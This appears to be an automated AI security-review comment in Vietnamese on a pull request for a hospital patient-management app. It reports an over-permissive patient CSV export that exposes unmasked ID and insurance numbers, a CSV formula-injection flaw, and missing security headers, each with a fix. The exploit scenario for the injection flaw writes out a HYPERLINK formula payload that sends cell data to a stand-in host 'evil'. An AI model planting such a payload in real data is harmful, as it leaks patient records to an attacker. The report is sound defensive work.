<!-- secagent-report -->
## 🛡️ AI Security Agent

**Code của PR này:** 🔴 2 lỗi cần sửa (2 do Agent tự tìm, công cụ quét không báo)

📋 9 cảnh báo khi quét ứng dụng đang chạy, xem cuối báo cáo · commit `35a9502`

### 🔴 Lỗi cần sửa

| | Mức | Lỗ hổng | Vị trí | Nguồn | Độ tin cậy |
|---|---|---|---|---|---|
| 🔴 TP | HIGH | Xuất CSV bệnh nhân cho DOCTOR/NURSE và không che CCCD, mã BHYT | `app/medicare/patient/router.py:98` | agent | 0.90 |
| 🔴 TP | MEDIUM | CSV injection: csv_response không trung hòa ô bắt đầu bằng = + - @ | `app/medicare/common/csv_export.py:15` | agent | 0.90 |

### Chi tiết

#### 🔴 TP · HIGH · Xuất CSV bệnh nhân cho DOCTOR/NURSE và không che CCCD, mã BHYT — `app/medicare/patient/router.py:98`

CWE-200 · OWASP A01 · vi phạm R-19 · độ tin cậy 0.90 · nguồn: agent

**Phân tích:** Route /patients/export dùng staff_user (gồm RECEPTIONIST, ADMIN, DOCTOR, NURSE), trong khi ma trận phân quyền chỉ cho ADMIN và RECEPTIONIST xuất danh sách. Ngoài ra rows lấy p.national_id và p.insurance_number thô, không qua policy.can_view_identifiers / _identifiers / mask như trang danh sách, vi phạm R-11 và R-19. Bác sĩ/y tá xuất được tối đa 5000 bệnh nhân trong phạm vi khoa kèm CCCD/BHYT đầy đủ.

**Kịch bản khai thác:** Một y tá đăng nhập gọi GET /patients/export và tải CSV chứa CCCD, mã BHYT, SĐT, địa chỉ đầy đủ của mọi bệnh nhân cùng khoa, dù giao diện chỉ hiển thị dạng bị che.

**Đề xuất sửa:** Trong app/medicare/patient/router.py, đổi dependency của export_patients sang editor_user (require_roles(*EDITORS) = RECEPTIONIST, ADMIN) thay vì staff_user. Khi dựng rows, dùng _identifiers(user, p) (policy.can_view_identifiers + mask) cho cột CCCD và Mã BHYT thay vì p.national_id / p.insurance_number. Thêm test doctor/nurse nhận 403.

#### 🔴 TP · MEDIUM · CSV injection: csv_response không trung hòa ô bắt đầu bằng = + - @ — `app/medicare/common/csv_export.py:15`

CWE-1236 · OWASP A05 · vi phạm R-19 · độ tin cậy 0.90 · nguồn: agent

**Phân tích:** csv_response ghi trực tiếp str(value) vào csv.writer. Họ tên, địa chỉ, SĐT do lễ tân/nhập liệu cung cấp có thể bắt đầu bằng =, +, -, @, tab hoặc xuống dòng và sẽ được Excel thực thi như công thức. R-19 yêu cầu trung hòa các ô này.

**Kịch bản khai thác:** Kẻ tấn công đăng ký bệnh nhân với họ tên/địa chỉ '=HYPERLINK(\"http://evil/?\"&A2,\"x\")'. Khi nhân viên mở CSV xuất ra bằng Excel, công thức chạy và rò rỉ dữ liệu hoặc thực thi lệnh.

**Đề xuất sửa:** Trong app/medicare/common/csv_export.py, thêm hàm trung hòa ô: nếu chuỗi bắt đầu bằng =, +, -, @, tab hoặc CR/LF thì thêm tiền tố dấu nháy đơn ('). Áp dụng cho mọi giá trị trong rows (và header) trước khi writerow. Thêm test với giá trị bắt đầu bằng '='. Nên cũng làm sạch ký tự lạ trong filename nếu sau này lấy từ đầu vào.

<details><summary>📋 Cảnh báo khi quét ứng dụng đang chạy (ZAP): 9</summary>

Các cảnh báo này đến từ việc quét ứng dụng đang chạy. Chúng thường là cấu hình chung của ứng dụng (ví dụ header bảo mật), có thể đã có từ trước PR này, và không làm PR bị chặn ở mức MEDIUM/LOW.

| Kết luận | Mức | Cảnh báo | Route | Phân tích | Đề xuất sửa |
|---|---|---|---|---|---|
| xác nhận | MEDIUM | 10020 (zap) | `GET /`, `GET /login` | Ứng dụng không đặt X-Frame-Options hay CSP frame-ancestors ở đâu. create_app chỉ thêm CatchAllErrors, Session, Metrics middleware; tìm trong app/ không thấy header nào. Trang có thể bị nhúng iframe (clickjacking), nhất là các form thay đổi dữ liệu bệnh nhân. | Thêm một middleware security headers trong app/medicare/main.py (create_app) đặt X-Frame-Options: DENY và CSP có frame-ancestors 'none' cho mọi response. |
| xác nhận | MEDIUM | 10038 (zap) | `POST /appointments`, `POST /appointments/{appointment_id}/confirm`, `POST /patients`, `POST /patients/{patient_id}/edit` | Không có Content-Security-Policy trong toàn app; không có lớp phòng thủ chiều sâu chống XSS cho các phản hồi (kể cả của POST /appointments). | Trong middleware security headers ở app/medicare/main.py, đặt Content-Security-Policy chặt (default-src 'self', frame-ancestors 'none') cho mọi response. |
| xác nhận | LOW | 10021 (zap) | `GET /`, `GET /health` | Thiếu X-Content-Type-Options: nosniff trên GET / vì không có middleware nào đặt header. | Thêm X-Content-Type-Options: nosniff qua middleware chung trong app/medicare/main.py. |
| xác nhận | LOW | 10038 (zap) | `GET /login` | Không có X-Content-Type-Options: nosniff ở đâu trong app (không có middleware đặt header). Rủi ro MIME sniffing thực nhưng thấp. | Trong middleware security headers chung ở app/medicare/main.py, đặt X-Content-Type-Options: nosniff cho mọi response. |

</details>

---
<sub>model `claude-sonnet-5-5` · chiến lược `agent` · 47.5 s · 6 lần gọi LLM · 20 lần gọi công cụ · 131461 token vào / 7172 token ra · ≈ $0.3346 · chạm giới hạn: không</sub>
